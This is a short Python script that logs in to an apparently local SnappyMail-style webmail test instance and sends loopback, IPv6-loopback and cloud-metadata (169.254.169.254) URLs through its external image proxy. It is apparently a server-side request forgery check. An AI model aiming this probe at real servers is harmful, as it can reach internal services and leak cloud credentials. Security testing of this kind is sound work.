import os
import base64, json, urllib.request, http.cookiejar
BASE="http://127.0.0.1:18100"
cj=http.cookiejar.CookieJar(); op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
def get(p):
    try:
        r=op.open(BASE+p); return r.status, r.headers.get("Content-Type"), r.read()[:40]
    except urllib.error.HTTPError as e: return e.code, e.headers.get("Content-Type"), e.read()[:40]
def post(a,pl):
    b=dict(pl); b["Action"]=a
    req=urllib.request.Request(BASE+"/?/Json/&q[]=/0/"+a,data=json.dumps(b).encode(),headers={"Content-Type":"application/json","X-SM-Token":TOKEN})
    return json.loads(op.open(req).read())
ad=json.loads(op.open(BASE+"/?/AppData/").read()); TOKEN=ad["System"]["token"]
post("Login",{"Email":"test1@example.com","Password":os.environ.get("SM_TEST_PASS1",""),"XToken":TOKEN,"Language":"en","SignMe":"DefaultOff"})
def px(u): return base64.urlsafe_b64encode(u.encode()).decode().rstrip("=")
for u in ["http://127.0.0.1:18100/x.png","http://localhost:18100/x.png",
          "http://169.254.169.254/latest/meta-data/","http://[::1]:80/x.png",
          "https://www.google.com/favicon.ico"]:
    st,ct,body = get("/?/ProxyExternal/"+px(u))
    print(f"{u:45s} -> {st} {ct} {body[:24]!r}")
